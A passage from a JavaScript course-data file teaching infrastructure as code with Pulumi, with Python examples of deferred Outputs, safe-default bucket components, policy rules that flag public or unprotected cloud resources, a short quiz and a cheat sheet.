    def __init__(self): self.wishes, self.done, self.order = {}, {}, []
    def resource(self, name, create, **inputs):
        """Only registers the wish. create(inputs) returns the properties that exist afterwards."""
        self.wishes[name] = (create, inputs)
        return lambda prop: Output(lambda: self.done[name][prop], {name})
    def up(self):
        def build(name):
            if name in self.done: return
            create, inputs = self.wishes[name]
            for value in inputs.values():
                if isinstance(value, Output): [build(n) for n in sorted(value.needs)]
            self.done[name] = create({k: v.compute() if isinstance(v, Output) else v for k, v in inputs.items()}); self.order.append(name)
        for name in self.wishes: build(name)

stack = Stack()
db = stack.resource("db", lambda i: {"address": f"db-{i['size']}.internal", "port": 5432}, size="small")
url = Output.format("postgresql://{}:{}/rides", db("address"), db("port"))
wrong = f"postgresql://{db('address')}/rides"
stack.resource("service", lambda i: {"url": i["url"]}, url=url)
print("registered:", list(stack.wishes), "| done:", stack.order, "| url needs:", set(url.needs))
stack.up()
print("order:     ", stack.order); print("right:     ", stack.done["service"]["url"]); print("wrong:     ", wrong)`, out: `registered: ['db', 'service'] | done: [] | url needs: {'db'}
order:      ['db', 'service']
right:      postgresql://db-small.internal:5432/rides
wrong:      postgresql://<Output: use apply or format>/rides
` }, { title: 'PYTHON', name: "rules.py", src: `from dataclasses import dataclass, field

@dataclass
class Resource:
    kind: str; name: str; props: dict = field(default_factory=dict); protect: bool = False

def safe_bucket(name, team, **extra):
    """A part of your own with good defaults: the twelve settings nobody should have to know."""
    return Resource("bucket", name, {"private": True, "encrypted": True, "versions": True, "team": team} | extra)

RULES = {"no team":              lambda r: "team" not in r.props,
         "public bucket":        lambda r: r.kind == "bucket" and not r.props.get("private"),
         "database unprotected": lambda r: r.kind == "database" and not r.protect,
         "open to the world":    lambda r: "0.0.0.0/0" in r.props.get("allow", []) and r.props.get("port") != 443}

def check(resources): return [f"{r.kind} {r.name}: {rule}" for r in resources for rule, broken in RULES.items() if broken(r)]

def norway(size):                                                  # the same program for every country, only the settings differ
    return [safe_bucket("invoices", "billing"), Resource("database", "rides", {"size": size, "team": "rides"}, protect=True),
            Resource("firewall", "web", {"port": 443, "allow": ["0.0.0.0/0"], "team": "platform"})]

clicked = [Resource("bucket", "backup-old"), Resource("database", "rides", {"size": "large", "team": "rides"}),
           Resource("firewall", "temporary", {"port": 5432, "allow": ["0.0.0.0/0"]})]
print("clicked together:", *check(clicked), sep="\\n  ")
print("from the program:", check(norway("small")) or "no finding")
print("the same input, the same plan:", norway("small") == norway("small"))`, out: `clicked together:
  bucket backup-old: no team
  bucket backup-old: public bucket
  database rides: database unprotected
  firewall temporary: no team
  firewall temporary: open to the world
from the program: no finding
the same input, the same plan: True
` }, { title: 'PYTHON', name: "infrastructure.py", norun: true, src: `# ---- Pulumi: __main__.py ----
import pulumi
import pulumi_aws as aws

config = pulumi.Config()                                           # Pulumi.norway.yaml
size = config.require("dbSize")

class SafeBucket(pulumi.ComponentResource):
    def __init__(self, name: str, team: str, opts: pulumi.ResourceOptions | None = None):
        super().__init__("rides:storage:SafeBucket", name, None, opts)
        child = pulumi.ResourceOptions(parent=self)
        self.bucket = aws.s3.Bucket(name, tags={"team": team}, opts=child)
        aws.s3.BucketPublicAccessBlock(name, bucket=self.bucket.id, block_public_acls=True, block_public_policy=True,
                                       ignore_public_acls=True, restrict_public_buckets=True, opts=child)
        self.register_outputs({"name": self.bucket.id})

db = aws.rds.Instance("rides", engine="postgres", instance_class=size, allocated_storage=100, username="rides",
                      manage_master_user_password=True,             # the cloud makes the password, it is not in the state
                      opts=pulumi.ResourceOptions(protect=True))
invoices = SafeBucket("invoices", team="billing")
pulumi.export("db_url", pulumi.Output.format("postgresql://{0}/rides", db.address))

# ---- AWS CDK: the same bucket ----
# class RidesStack(cdk.Stack):
#     def __init__(self, scope, id, **kw):
#         super().__init__(scope, id, **kw)
#         bucket = s3.Bucket(self, "invoices", versioned=True, block_public_access=s3.BlockPublicAccess.BLOCK_ALL,
#                            removal_policy=cdk.RemovalPolicy.RETAIN)
#         bucket.grant_read(function)
#
# ---- Terraform / OpenTofu: the same bucket ----
# resource "aws_s3_bucket" "invoices" {
#   bucket = "rides-invoices"
#   tags   = { team = "billing" }
#   lifecycle { prevent_destroy = true }
# }
#
# ---- in the pipeline ----
# pull request:  pulumi preview --stack norway --diff              → the plan as a comment
# main:          pulumi up --stack norway --yes                    → with approval for production
# every night:   pulumi preview --refresh --expect-no-changes      → drift?` }],
  quiz: [["A plan shows `+-` beside the database. What does this mean?",["It is changed in place","It is replaced: a new empty one, the old one is deleted","It gets more memory"],1,"Read these lines first, and protect everything that holds data."],["Why does `f\"postgresql://{db.address}/rides\"` not work in Pulumi?",["f-strings are forbidden","The address contains blanks","The address is an Output, a value that only comes later"],2,"Use `Output.format` or `apply`."],["Somebody has doubled the disk in the console. What happens at the next `pulumi up --refresh`?",["The plan wants to turn it back to the value in the code","Nothing, clicks count more","The program is adapted automatically"],0,"Drift: take it over into the code or reverse it on purpose."]],
  cheat: ["Program = wanted state; engine compares it with state and cloud → plan → carry out.","`pulumi preview` · `up` · `refresh` · `import` · `destroy`; a stack per environment, `Pulumi.<stack>.yaml`.","`Output`: `apply`, `Output.format`, `Output.all`. Never in an f-string. Dependencies follow from it.","Read the plan: first `-` and `+-`. `protect=True`, `aliases` when renaming, `ignore_changes` for foreign values.","State: common place, locked, secret. Drift: nightly preview with `--expect-no-changes`.","CDK: Python → CloudFormation, only AWS. Terraform/OpenTofu: HCL. CDKTF ended in December 2025.","Boring code: no time, no chance, no foreign input. Good defaults in components, rules on the plan.","Divide stacks by frequency and danger. Only the pipeline runs `up`, signed in by OIDC."],
}),
/* == end iac-pulumi == */
};
